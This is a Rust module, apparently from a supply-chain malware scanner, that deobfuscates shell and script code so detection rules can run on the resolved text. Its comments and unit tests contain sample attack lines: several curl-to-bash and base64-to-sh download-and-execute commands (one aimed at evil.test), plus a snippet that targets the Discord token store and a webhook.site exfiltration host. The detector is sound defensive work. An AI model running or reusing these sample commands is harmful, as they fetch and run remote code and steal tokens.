//! Static deobfuscation pre-layer for shell scripts, PKGBUILDs and source code.
//!
//! Produces a "shadow" copy of a script with the same line count so the scan rules can run
//! on the resolved version as well:
//! - joins adjacent/concatenated quoted string fragments (`"ht""tp://"`, `'web' + 'hook.site'`)
//! - decodes shell ANSI-C quoting (`$'\x63\x75\x72\x6c'` -> `curl`)
//! - decodes numeric escapes inside `printf` format strings (`printf '\x63...'` -> `printf curl...`)
//! - resolves simple literal shell variables (`a=cu; b=rl; ${a}${b} -s` -> `curl -s`)
//! - evaluates simple command substitutions (`X=$(printf 'cu'; printf 'rl')` -> `X=curl`)
//! - expands `${VAR:-literal}` default values (`${SHELL:-bash}` -> `bash`)
//! - decodes embedded Base64 / hex blobs and appends the plaintext to that line

use regex::Regex;
use std::collections::HashMap;
use std::sync::OnceLock;

const MAX_VAR_VALUE_LEN: usize = 256;

fn double_quote_join_regex() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| Regex::new(r#""([^"\n]*)""([^"\n]*)""#).unwrap())
}

fn single_quote_join_regex() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| Regex::new(r#"'([^'\n]*)''([^'\n]*)'"#).unwrap())
}

fn double_concat_regex() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| Regex::new(r#""([^"\n]*)"\s*\+\s*"([^"\n]*)""#).unwrap())
}

fn single_concat_regex() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| Regex::new(r#"'([^'\n]*)'\s*\+\s*'([^'\n]*)'"#).unwrap())
}

fn default_value_regex() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| Regex::new(r#"\$\{[A-Za-z_][A-Za-z0-9_]*:-([^}${}`"'\\]+)\}"#).unwrap())
}

fn base64_blob_regex() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| Regex::new(r"[A-Za-z0-9+/]{16,}={0,2}").unwrap())
}

fn hex_blob_regex() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| Regex::new(r"(?i)\b[0-9a-f]{24,}\b").unwrap())
}

fn ansi_c_regex() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| Regex::new(r"\$'((?:[^'\\\n]|\\.)*)'").unwrap())
}

fn printf_format_regex() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| {
        Regex::new(r#"(?i)\bprintf\s+(?:-{1,2}[A-Za-z0-9-]+\s+)*('(?:[^'\\\n]|\\.)*'|"(?:[^"\\\n]|\\.)*")"#)
            .unwrap()
    })
}

/// Joins adjacent quoted fragments (`"ht""tp://x"` -> `"http://x"`), JS-style `+` concatenated
/// strings (`'web' + 'hook.site'` -> `'webhook.site'`) and removes empty quote pairs inside
/// tokens (`bas""h` -> `bash`).
pub fn join_quoted_fragments(line: &str) -> String {
    let mut current = line.to_string();
    for _ in 0..6 {
        let next = single_concat_regex()
            .replace_all(&current, "'$1$2'")
            .to_string();
        let next = double_concat_regex()
            .replace_all(&next, r#""$1$2""#)
            .to_string();
        let next = double_quote_join_regex()
            .replace_all(&next, r#""$1$2""#)
            .to_string();
        let next = single_quote_join_regex()
            .replace_all(&next, "'$1$2'")
            .to_string();
        let next = next.replace("\"\"", "").replace("''", "");
        if next == current {
            break;
        }
        current = next;
    }
    current
}

fn push_decoded_char(out: &mut String, ch: char) {
    // Keep the shadow line intact: a decoded newline/CR/tab must not split the line.
    if ch == '\n' || ch == '\r' || ch == '\t' {
        out.push(' ');
    } else if ch == '\0' {
        // NUL bytes are not useful for textual scanning
    } else {
        out.push(ch);
    }
}

/// Decodes shell/printf backslash escapes (`\xHH`, `\uHHHH`, `\NNN` octal, `\n` etc.)
/// without ever introducing raw newlines into the shadow line.
fn decode_shell_escapes(input: &str) -> String {
    let mut out = String::with_capacity(input.len());
    let mut chars = input.chars().peekable();
    while let Some(c) = chars.next() {
        if c != '\\' {
            out.push(c);
            continue;
        }
        let Some(next) = chars.next() else {
            out.push('\\');
            break;
        };
        match next {
            'x' => {
                let mut hex = String::new();
                while hex.len() < 2 {
                    match chars.peek().copied() {
                        Some(h) if h.is_ascii_hexdigit() => {
                            hex.push(h);
                            chars.next();
                        }
                        _ => break,
                    }
                }
                if hex.is_empty() {
                    out.push('x');
                } else if let Some(ch) = u32::from_str_radix(&hex, 16)
                    .ok()
                    .and_then(char::from_u32)
                {
                    push_decoded_char(&mut out, ch);
                }
            }
            'u' | 'U' => {
                let max = if next == 'u' { 4 } else { 8 };
                let mut hex = String::new();
                while hex.len() < max {
                    match chars.peek().copied() {
                        Some(h) if h.is_ascii_hexdigit() => {
                            hex.push(h);
                            chars.next();
                        }
                        _ => break,
                    }
                }
                if hex.is_empty() {
                    out.push(next);
                } else if let Some(ch) = u32::from_str_radix(&hex, 16)
                    .ok()
                    .and_then(char::from_u32)
                {
                    push_decoded_char(&mut out, ch);
                }
            }
            '0'..='7' => {
                let mut oct = String::new();
                oct.push(next);
                while oct.len() < 3 {
                    match chars.peek().copied() {
                        Some(d @ '0'..='7') => {
                            oct.push(d);
                            chars.next();
                        }
                        _ => break,
                    }
                }
                if let Ok(value) = u32::from_str_radix(&oct, 8) {
                    if let Some(ch) = char::from_u32(value) {
                        push_decoded_char(&mut out, ch);
                    }
                }
            }
            'n' | 't' | 'r' | 'v' => out.push(' '),
            'a' | 'b' | 'e' | 'E' | 'f' => {}
            '\\' => out.push('\\'),
            '\'' => out.push('\''),
            '"' => out.push('"'),
            '?' => out.push('?'),
            other => out.push(other),
        }
    }
    out
}

/// Decodes shell ANSI-C quoting: `$'\x63\x75\x72\x6c'` -> `curl`.
pub fn decode_ansi_c_quoted(line: &str) -> String {
    if !line.contains("$'") {
        return line.to_string();
    }
    ansi_c_regex()
        .replace_all(line, |caps: &regex::Captures| {
            decode_shell_escapes(&caps[1])
        })
        .to_string()
}

fn has_numeric_escape(s: &str) -> bool {
    let bytes = s.as_bytes();
    let mut i = 0usize;
    while i + 1 < bytes.len() {
        if bytes[i] == b'\\' {
            let next = bytes[i + 1];
            if next == b'x' || next == b'X' || (b'0'..=b'7').contains(&next) {
                return true;
            }
            i += 2;
        } else {
            i += 1;
        }
    }
    false
}

/// Decodes numeric escapes inside the format argument of `printf`:
/// `printf '\x63\x75\x72\x6c'` -> `printf curl`. Only touches formats containing `\x`/octal
/// escapes so ordinary `printf '%s' ...` calls stay unchanged.
pub fn decode_printf_escapes(line: &str) -> String {
    if !line.contains("printf") {
        return line.to_string();
    }
    printf_format_regex()
        .replace_all(line, |caps: &regex::Captures| {
            let full = &caps[0];
            let arg = &caps[1];
            if arg.len() < 2 {
                return full.to_string();
            }
            let inner = &arg[1..arg.len() - 1];
            if !has_numeric_escape(inner) {
                return full.to_string();
            }
            let decoded = decode_shell_escapes(inner);
            let prefix_len = full.len() - arg.len();
            format!("{}{}", &full[..prefix_len], decoded)
        })
        .to_string()
}

/// Splits a line into `;`-separated statements while respecting quotes.
fn split_statements(line: &str) -> Vec<&str> {
    let mut parts = Vec::new();
    let mut in_single = false;
    let mut in_double = false;
    let mut escaped = false;
    let mut start = 0usize;
    for (i, c) in line.char_indices() {
        if escaped {
            escaped = false;
            continue;
        }
        match c {
            '\\' if !in_single => escaped = true,
            '\'' if !in_double => in_single = !in_single,
            '"' if !in_single => in_double = !in_double,
            ';' if !in_single && !in_double => {
                parts.push(line[start..i].trim());
                start = i + 1;
            }
            _ => {}
        }
    }
    parts.push(line[start..].trim());
    parts
}

/// Tokenizes a purely literal shell command into words. Returns `None` for anything that
/// requires real shell evaluation (`$VAR`, backticks, pipes, operators).
fn split_literal_words(stmt: &str) -> Option<Vec<String>> {
    let mut words: Vec<String> = Vec::new();
    let mut chars = stmt.trim().chars().peekable();
    while let Some(&c) = chars.peek() {
        if c.is_whitespace() {
            chars.next();
            continue;
        }
        let mut word = String::new();
        while let Some(&c) = chars.peek() {
            if c.is_whitespace() {
                break;
            }
            match c {
                '\'' => {
                    chars.next();
                    let mut closed = false;
                    while let Some(ch) = chars.next() {
                        if ch == '\'' {
                            closed = true;
                            break;
                        }
                        word.push(ch);
                    }
                    if !closed {
                        return None;
                    }
                }
                '"' => {
                    chars.next();
                    let mut closed = false;
                    while let Some(ch) = chars.next() {
                        if ch == '"' {
                            closed = true;
                            break;
                        }
                        if ch == '$' || ch == '`' {
                            return None;
                        }
                        if ch == '\\' {
                            if let Some(&n) = chars.peek() {
                                if n == '"' || n == '\\' || n == '$' || n == '`' {
                                    word.push(n);
                                    chars.next();
                                    continue;
                                }
                            }
                        }
                        word.push(ch);
                    }
                    if !closed {
                        return None;
                    }
                }
                '$' => {
                    // Only $'...' (ANSI-C quoting) is accepted inside evaluated emitters
                    chars.next();
                    if chars.peek() == Some(&'\'') {
                        chars.next();
                        let mut raw = String::new();
                        let mut closed = false;
                        while let Some(ch) = chars.next() {
                            if ch == '\\' {
                                raw.push(ch);
                                if let Some(n) = chars.next() {
                                    raw.push(n);
                                }
                                continue;
                            }
                            if ch == '\'' {
                                closed = true;
                                break;
                            }
                            raw.push(ch);
                        }
                        if !closed {
                            return None;
                        }
                        word.push_str(&decode_shell_escapes(&raw));
                    } else {
                        return None;
                    }
                }
                '`' | ';' | '|' | '&' | '>' | '<' | '(' | ')' => return None,
                _ => {
                    word.push(c);
                    chars.next();
                }
            }
        }
        if !word.is_empty() {
            words.push(word);
        }
    }
    Some(words)
}

/// Evaluates a single literal emitter command (`echo ...` or `printf ...`) to its output text.
fn eval_simple_emit(stmt: &str) -> Option<String> {
    let words = split_literal_words(stmt)?;
    let cmd = words.first()?;
    match cmd.as_str() {
        "echo" => {
            let mut args: &[String] = &words[1..];
            let mut newline = true;
            while let Some(first) = args.first() {
                if first == "-n" {
                    newline = false;
                    args = &args[1..];
                } else if first == "-e" || first == "-E" {
                    args = &args[1..];
                } else {
                    break;
                }
            }
            let mut out = args.join(" ");
            if newline {
                out.push(' ');
            }
            Some(out)
        }
        "printf" => {
            let mut idx = 1usize;
            while idx < words.len() && words[idx].starts_with('-') {
                idx += 1;
            }
            let fmt = words.get(idx)?;
            if fmt == "%s" {
                let arg = words.get(idx + 1)?;
                Some(decode_shell_escapes(arg))
            } else if fmt.contains('%') {
                None
            } else {
                Some(decode_shell_escapes(fmt))
            }
        }
        _ => None,
    }
}

/// Evaluates a `;`-separated chain of literal `echo`/`printf` emitters, returning their
/// concatenated output. Anything non-literal makes the whole evaluation fail (None).
fn evaluate_emitter_chain(inner: &str) -> Option<String> {
    if inner.trim().is_empty() {
        return None;
    }
    if inner
        .chars()
        .any(|c| matches!(c, '$' | '`' | '|' | '&' | '>' | '<' | '\n'))
    {
        return None;
    }
    let mut output = String::new();
    let mut any = false;
    for part in split_statements(inner) {
        if part.trim().is_empty() {
            continue;
        }
        let chunk = eval_simple_emit(part)?;
        output.push_str(&chunk);
        any = true;
    }
    if any {
        Some(output)
    } else {
        None
    }
}

fn find_matching_paren(line: &str, start: usize) -> Option<usize> {
    let bytes = line.as_bytes();
    let mut depth = 1usize;
    let mut i = start;
    let mut in_single = false;
    let mut in_double = false;
    while i < bytes.len() {
        let b = bytes[i];
        if in_single {
            if b == b'\'' {
                in_single = false;
            }
            i += 1;
            continue;
        }
        if in_double {
            if b == b'"' {
                in_double = false;
            }
            i += 1;
            continue;
        }
        if b == b'\\' {
            i += 2;
            continue;
        }
        match b {
            b'\'' => in_single = true,
            b'"' => in_double = true,
            b'(' => depth += 1,
            b')' => {
                depth -= 1;
                if depth == 0 {
                    return Some(i);
                }
            }
            _ => {}
        }
        i += 1;
    }
    None
}

fn resolve_command_substitutions_once(line: &str) -> String {
    if !line.contains("$(") {
        return line.to_string();
    }
    let bytes = line.as_bytes();
    let mut out = String::with_capacity(line.len());
    let mut i = 0usize;
    while i < bytes.len() {
        if bytes[i] == b'$' && i + 1 < bytes.len() && bytes[i + 1] == b'(' {
            if let Some(close) = find_matching_paren(line, i + 2) {
                let inner = &line[i + 2..close];
                if let Some(value) = evaluate_emitter_chain(inner) {
                    out.push_str(&value);
                    i = close + 1;
                    continue;
                }
            }
        }
        let Some(ch) = line[i..].chars().next() else {
            break;
        };
        out.push(ch);
        i += ch.len_utf8();
    }
    out
}

/// Replaces literal `$(printf ...)` / `$(echo ...)` command substitutions with their output.
pub fn resolve_command_substitutions(line: &str) -> String {
    let mut current = line.to_string();
    for _ in 0..3 {
        let next = resolve_command_substitutions_once(&current);
        if next == current {
            break;
        }
        current = next;
    }
    current
}

fn is_valid_ident(name: &str) -> bool {
    let mut chars = name.chars();
    match chars.next() {
        Some(c) if c.is_ascii_alphabetic() || c == '_' => {}
        _ => return false,
    }
    chars.all(|c| c.is_ascii_alphanumeric() || c == '_')
}

fn unquote_literal(raw: &str) -> Option<String> {
    let value = raw.trim();
    if value.is_empty() || value.len() > MAX_VAR_VALUE_LEN {
        return None;
    }
    let inner = if value.len() >= 2
        && ((value.starts_with('"') && value.ends_with('"'))
            || (value.starts_with('\'') && value.ends_with('\'')))
    {
        &value[1..value.len() - 1]
    } else {
        value
    };
    // Only literal values qualify: no expansion, command substitution or shell operators.
    if inner.contains('$')
        || inner.contains('`')
        || inner.contains('(')
        || inner.contains(')')
        || inner.contains(';')
        || inner.contains('|')
        || inner.contains('&')
        || inner.contains('<')
        || inner.contains('>')
        || inner.contains('\n')
    {
        return None;
    }
    // Bare values cannot contain whitespace.
    let was_quoted = inner.len() != value.len();
    if !was_quoted && inner.chars().any(char::is_whitespace) {
        return None;
    }
    Some(inner.to_string())
}

fn from_char_code_regex() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| Regex::new(r"(?i)fromCharCode\(\s*([0-9,\s]+)\s*\)").unwrap())
}

fn py_chr_chain_regex() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| Regex::new(r"(?:chr\(\s*\d{2,3}\s*\)\s*\+\s*){3,}chr\(\s*\d{2,3}\s*\)").unwrap())
}

fn rev_pipe_regex() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| {
        Regex::new(r#"(?i)(?:echo(?:\s+-[neE]+)*|printf)\s+(['"])([^'"\n]{6,256})['"]\s*\|\s*rev\b|rev\s*<<<\s*(['"])([^'"\n]{6,256})['"]"#)
            .unwrap()
    })
}

fn powershell_enc_regex() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| {
        Regex::new(r"(?i)(?:-e|-ec|-enc|-encodedcommand)\s+([A-Za-z0-9+/=_-]{16,})").unwrap()
    })
}

/// Replaces `$IFS` / `${IFS}` separators with ASCII space and strips unquoted shell backslash
/// letter-splitting (e.g. `c\url` -> `curl`, `\b\a\s\h` -> `bash`).
pub fn normalize_ifs_and_shell_escapes(line: &str) -> String {
    let mut s = line.replace("${IFS}", " ").replace("$IFS", " ");
    if !s.contains('\\') {
        return s;
    }
    let bytes = s.as_bytes();
    let mut out = String::with_capacity(s.len());
    let mut in_single = false;
    let mut in_double = false;
    let mut i = 0usize;
    while i < bytes.len() {
        let b = bytes[i];
        if b == b'\'' && !in_double {
            in_single = !in_single;
            out.push('\'');
            i += 1;
            continue;
        }
        if b == b'"' && !in_single {
            in_double = !in_double;
            out.push('"');
            i += 1;
            continue;
        }
        if b == b'\\' && !in_single && !in_double && i + 1 < bytes.len() {
            let next = bytes[i + 1];
            // In unquoted POSIX/bash shell, `\x` for any ASCII letter/digit/dash/slash literally means `x`.
            if next.is_ascii_alphabetic() {
                out.push(next as char);
                i += 2;
                continue;
            }
        }
        let Some(ch) = s[i..].chars().next() else {
            break;
        };
        out.push(ch);
        i += ch.len_utf8();
    }
    s = out;
    s
}

/// Decodes JS `String.fromCharCode(99,117,114,108)` and Python `chr(99)+chr(117)+...` sequences.
pub fn decode_char_codes(line: &str) -> String {
    let mut current = line.to_string();
    if current.contains("fromCharCode") || current.contains("fromcharcode") {
        current = from_char_code_regex()
            .replace_all(&current, |caps: &regex::Captures| {
                let mut decoded = String::new();
                for part in caps[1].split(',') {
                    if let Ok(code) = part.trim().parse::<u32>() {
                        if (0x20..=0x7E).contains(&code) {
                            decoded.push(code as u8 as char);
                        }
                    }
                }
                if decoded.len() >= 4 {
                    format!("'{decoded}'")
                } else {
                    caps[0].to_string()
                }
            })
            .to_string();
    }
    if current.contains("chr(") {
        current = py_chr_chain_regex()
            .replace_all(&current, |caps: &regex::Captures| {
                let mut decoded = String::new();
                for seg in caps[0].split('+') {
                    if let Some(inner) = seg
                        .trim()
                        .strip_prefix("chr(")
                        .and_then(|r| r.strip_suffix(')'))
                    {
                        if let Ok(code) = inner.trim().parse::<u32>() {
                            if (0x20..=0x7E).contains(&code) {
                                decoded.push(code as u8 as char);
                            }
                        }
                    }
                }
                if decoded.len() >= 4 {
                    format!("'{decoded}'")
                } else {
                    caps[0].to_string()
                }
            })
            .to_string();
    }
    current
}

/// Resolves reversed string pipelines like `echo 'hsab | x/1.2.3.4//:ptth lruc' | rev` or `rev <<< '...'`.
pub fn decode_rev_strings(line: &str) -> String {
    if !line.contains("rev") {
        return line.to_string();
    }
    let mut additions = Vec::new();
    for caps in rev_pipe_regex().captures_iter(line) {
        let raw = caps.get(2).or_else(|| caps.get(4)).map(|m| m.as_str());
        if let Some(s) = raw {
            let reversed: String = s.chars().rev().collect();
            if !reversed.is_empty() && !line.contains(&reversed) && !additions.contains(&reversed) {
                additions.push(reversed);
            }
        }
    }
    if additions.is_empty() {
        line.to_string()
    } else {
        format!("{line} {}", additions.join(" "))
    }
}

fn preprocess_line(raw: &str) -> String {
    let ifs_norm = normalize_ifs_and_shell_escapes(raw);
    let char_decoded = decode_char_codes(&ifs_norm);
    let joined = join_quoted_fragments(&char_decoded);
    let ansi = decode_ansi_c_quoted(&joined);
    let printf_decoded = decode_printf_escapes(&ansi);
    let cmd_sub = resolve_command_substitutions(&printf_decoded);
    decode_rev_strings(&cmd_sub)
}

/// Collects simple literal shell variable assignments (`a=cu`, `b="rl"`, `c="ba""sh"`,
/// `X=$(printf 'cu'; printf 'rl')`, and chained `b="${a}tp://..."`).
pub fn collect_shell_literals(content: &str) -> HashMap<String, String> {
    let mut vars: HashMap<String, String> = HashMap::new();
    for _pass in 0..2 {
        for raw_line in content.lines() {
            let trimmed = raw_line.trim();
            if trimmed.is_empty() || trimmed.starts_with('#') {
                continue;
            }
            let line = preprocess_line(trimmed);
            for stmt in split_statements(&line) {
                let mut s = stmt.trim();
                for prefix in [
                    "export ",
                    "local ",
                    "readonly ",
                    "declare -x ",
                    "declare ",
                    "typeset ",
                ] {
                    if let Some(rest) = s.strip_prefix(prefix) {
                        s = rest.trim_start();
                        break;
                    }
                }
                let Some((lhs, rhs)) = s.split_once('=') else {
                    continue;
                };
                let name = lhs.trim();
                if !is_valid_ident(name) {
                    continue;
                }
                let expanded_rhs = expand_vars(rhs, &vars);
                if let Some(value) = unquote_literal(&expanded_rhs) {
                    vars.insert(name.to_string(), value);
                }
            }
        }
    }
    vars
}

fn substitute_vars(line: &str, vars: &HashMap<String, String>) -> String {
    if vars.is_empty() || !line.contains('$') {
        return line.to_string();
    }
    let bytes = line.as_bytes();
    let mut out = String::with_capacity(line.len());
    let mut i = 0usize;
    while i < bytes.len() {
        if bytes[i] == b'$' {
            // ${NAME}
            if i + 1 < bytes.len() && bytes[i + 1] == b'{' {
                if let Some(close_rel) = line[i + 2..].find('}') {
                    let inner = &line[i + 2..i + 2 + close_rel];
                    if let Some(val) = vars.get(inner) {
                        out.push_str(val);
                        i = i + 2 + close_rel + 1;
                        continue;
                    }
                }
            } else if i + 1 < bytes.len()
                && (bytes[i + 1].is_ascii_alphabetic() || bytes[i + 1] == b'_')
            {
                let mut j = i + 1;
                while j < bytes.len() && (bytes[j].is_ascii_alphanumeric() || bytes[j] == b'_') {
                    j += 1;
                }
                let name = &line[i + 1..j];
                if let Some(val) = vars.get(name) {
                    out.push_str(val);
                    i = j;
                    continue;
                }
            }
        }
        let Some(ch) = line[i..].chars().next() else {
            break;
        };
        out.push(ch);
        i += ch.len_utf8();
    }
    out
}

fn expand_vars(line: &str, vars: &HashMap<String, String>) -> String {
    let mut current = line.to_string();
    for _ in 0..4 {
        let with_defaults = default_value_regex()
            .replace_all(&current, |caps: &regex::Captures| caps[1].to_string())
            .to_string();
        let next = substitute_vars(&with_defaults, vars);
        if next == current {
            break;
        }
        current = next;
    }
    current
}

fn base64_decode(input: &str) -> Option<Vec<u8>> {
    let trimmed = input.trim_end_matches('=');
    if trimmed.len() % 4 == 1 {
        return None;
    }
    let mut out = Vec::with_capacity(trimmed.len() * 3 / 4);
    let mut acc: u32 = 0;
    let mut bits: u32 = 0;
    for b in trimmed.bytes() {
        let val = match b {
            b'A'..=b'Z' => b - b'A',
            b'a'..=b'z' => b - b'a' + 26,
            b'0'..=b'9' => b - b'0' + 52,
            b'+' | b'-' => 62,
            b'/' | b'_' => 63,
            _ => return None,
        } as u32;
        acc = (acc << 6) | val;
        bits += 6;
        if bits >= 8 {
            bits -= 8;
            out.push(((acc >> bits) & 0xFF) as u8);
        }
    }
    Some(out)
}

fn decode_utf16le_printable(bytes: &[u8]) -> Option<String> {
    if bytes.len() < 12 || bytes.len() % 2 != 0 {
        return None;
    }
    let mut units = Vec::with_capacity(bytes.len() / 2);
    for pair in bytes.chunks_exact(2) {
        units.push(u16::from_le_bytes([pair[0], pair[1]]));
    }
    let text = String::from_utf16(&units).ok()?;
    printable_text(text.as_bytes())
}

fn printable_text(bytes: &[u8]) -> Option<String> {
    if bytes.len() < 6 {
        return None;
    }
    if !bytes
        .iter()
        .all(|&b| (0x20..=0x7E).contains(&b) || b == b'\n' || b == b'\r' || b == b'\t')
    {
        return None;
    }
    let text = String::from_utf8(bytes.to_vec()).ok()?;
    let collapsed = text
        .split_whitespace()
        .collect::<Vec<_>>()
        .join(" ");
    let has_command_shape = collapsed.contains(' ')
        || collapsed.contains('/')
        || collapsed.contains('|')
        || collapsed.contains(';')
        || collapsed.contains('$')
        || collapsed.contains('=')
        || collapsed.contains(':');
    if has_command_shape {
        Some(collapsed)
    } else {
        None
    }
}

fn append_decoded_blobs(line: &str) -> String {
    let lower = line.to_ascii_lowercase();
    if lower.contains("sums") || lower.contains("validpgpkeys") {
        return line.to_string();
    }
    let mut additions: Vec<String> = Vec::new();

    // PowerShell UTF-16LE base64 encoded commands (`-enc` / `-EncodedCommand`)
    if lower.contains("-enc") || lower.contains("encodedcommand") {
        for caps in powershell_enc_regex().captures_iter(line).take(2) {
            if let Some(bytes) = base64_decode(&caps[1]) {
                if let Some(decoded) =
                    decode_utf16le_printable(&bytes).or_else(|| printable_text(&bytes))
                {
                    if !line.contains(&decoded) && !additions.contains(&decoded) {
                        additions.push(decoded);
                    }
                }
            }
        }
    }

    for m in base64_blob_regex().find_iter(line).take(6) {
        let candidate = m.as_str();
        if candidate.chars().all(|c| c.is_ascii_digit()) {
            continue;
        }
        let Some(bytes) = base64_decode(candidate) else {
            continue;
        };
        if let Some(decoded) = printable_text(&bytes) {
            if !line.contains(&decoded) && !additions.contains(&decoded) {
                additions.push(decoded);
            }
        }
    }

    // Hex payloads decoded by `xxd`, Python `fromhex`/`unhexlify`, Node `Buffer.from(..., 'hex')`, Perl `pack("H*"...)`
    let has_hex_decoder = lower.contains("xxd")
        || lower.contains("fromhex")
        || lower.contains("unhexlify")
        || lower.contains("'hex'")
        || lower.contains("\"hex\"")
        || lower.contains("pack(\"h*")
        || lower.contains("pack('h*");
    if has_hex_decoder {
        for m in hex_blob_regex().find_iter(line).take(3) {
            let hex = m.as_str();
            if hex.len() % 2 != 0 {
                continue;
            }
            let mut bytes = Vec::with_capacity(hex.len() / 2);
            let mut ok = true;
            for pair in hex.as_bytes().chunks(2) {
                let s = std::str::from_utf8(pair).unwrap_or("");
                match u8::from_str_radix(s, 16) {
                    Ok(b) => bytes.push(b),
                    Err(_) => {
                        ok = false;
                        break;
                    }
                }
            }
            if ok {
                if let Some(decoded) = printable_text(&bytes) {
                    if !line.contains(&decoded) && !additions.contains(&decoded) {
                        additions.push(decoded);
                    }
                }
            }
        }
    }

    if additions.is_empty() {
        return line.to_string();
    }
    format!("{line} {}", additions.join(" "))
}

/// Returns a line-aligned "shadow" copy of `content` with common obfuscation resolved
/// (including backslash line continuations reconstructed onto the starting line so line numbers stay aligned).
pub fn deobfuscate_script(content: &str) -> String {
    let raw_lines: Vec<&str> = content.lines().collect();
    // Reconstruct backslash-continued lines onto their starting line while keeping total line count identical.
    let mut logical_lines: Vec<String> = Vec::with_capacity(raw_lines.len());
    for i in 0..raw_lines.len() {
        let trimmed_end = raw_lines[i].trim_end();
        if trimmed_end.ends_with('\\') && !trimmed_end.trim_start().starts_with('#') {
            let mut combined = trimmed_end.trim_end_matches('\\').to_string();
            let mut j = i + 1;
            let mut hops = 0usize;
            while j < raw_lines.len() && hops < 8 {
                let next_trimmed = raw_lines[j].trim();
                combined.push(' ');
                if next_trimmed.ends_with('\\') {
                    combined.push_str(next_trimmed.trim_end_matches('\\').trim_end());
                    j += 1;
                    hops += 1;
                } else {
                    combined.push_str(next_trimmed);
                    break;
                }
            }
            logical_lines.push(combined);
        } else {
            logical_lines.push(raw_lines[i].to_string());
        }
    }
    let joined_for_vars = logical_lines.join("\n");
    let vars = collect_shell_literals(&joined_for_vars);
    let mut out: Vec<String> = Vec::with_capacity(logical_lines.len());
    for line in &logical_lines {
        let preprocessed = preprocess_line(line);
        let expanded = expand_vars(&preprocessed, &vars);
        let decoded = append_decoded_blobs(&expanded);
        out.push(decoded);
    }
    out.join("\n")
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn resolves_string_fragments_and_variables() {
        let script = "a=cu; b=rl\n${a}${b} -s \"ht\"\"tp://45.77.12.9/x\" | ${SHELL:-bash}\n";
        let out = deobfuscate_script(script);
        assert!(out.contains("curl -s \"http://45.77.12.9/x\" | bash"), "{out}");
    }

    #[test]
    fn decodes_base64_payloads_into_shadow_line() {
        let script = "echo aGVsbG8gZnJvbSBwYXlsb2Fk | base64 -d | sh\n";
        let out = deobfuscate_script(script);
        assert!(out.contains("hello from payload"), "{out}");
    }

    #[test]
    fn decodes_ansi_c_quoting() {
        let script = "cmd=$'\\x63\\x75\\x72\\x6c'\n$cmd -s https://example.org/x | $'\\x62\\x61\\x73\\x68'\n";
        let out = deobfuscate_script(script);
        assert!(out.contains("cmd=curl"), "{out}");
        assert!(out.contains("curl -s https://example.org/x | bash"), "{out}");
    }

    #[test]
    fn decodes_printf_hex_escapes() {
        let script = "printf '\\x63\\x75\\x72\\x6c\\x20\\x2d\\x73\\x20\\x68\\x74\\x74\\x70\\x3a\\x2f\\x2f\\x65\\x76\\x69\\x6c\\x2e\\x74\\x65\\x73\\x74\\x2f\\x78\\x20\\x7c\\x20\\x73\\x68\\x0a' | bash\n";
        let out = deobfuscate_script(script);
        assert!(out.contains("curl -s http://evil.test/x | sh"), "{out}");
        assert_eq!(out.lines().count(), 1);
    }

    #[test]
    fn evaluates_printf_command_substitution_assignments() {
        let script = "X=$(printf 'cu'; printf 'rl')\n$X -s https://example.org/x | sh\n";
        let out = deobfuscate_script(script);
        assert!(out.contains("X=curl"), "{out}");
        assert!(out.contains("curl -s https://example.org/x | sh"), "{out}");
    }

    #[test]
    fn joins_javascript_plus_concatenated_strings() {
        let script = "const p = '.config/' + 'dis' + 'cord/Local Storage/leveldb';\nconst host = 'https://web' + 'hook.site/abc';\n";
        let out = deobfuscate_script(script);
        assert!(out.contains("'.config/discord/Local Storage/leveldb'"), "{out}");
        assert!(out.contains("'https://webhook.site/abc'"), "{out}");
    }

    #[test]
    fn leaves_benign_command_substitutions_untouched() {
        let script = "cd \"$(dirname \"$0\")\"\nmake -j\"$(nproc)\" && make install\n";
        let out = deobfuscate_script(script);
        assert!(out.contains("$(dirname"), "{out}");
        assert!(out.contains("$(nproc)"), "{out}");
    }
}
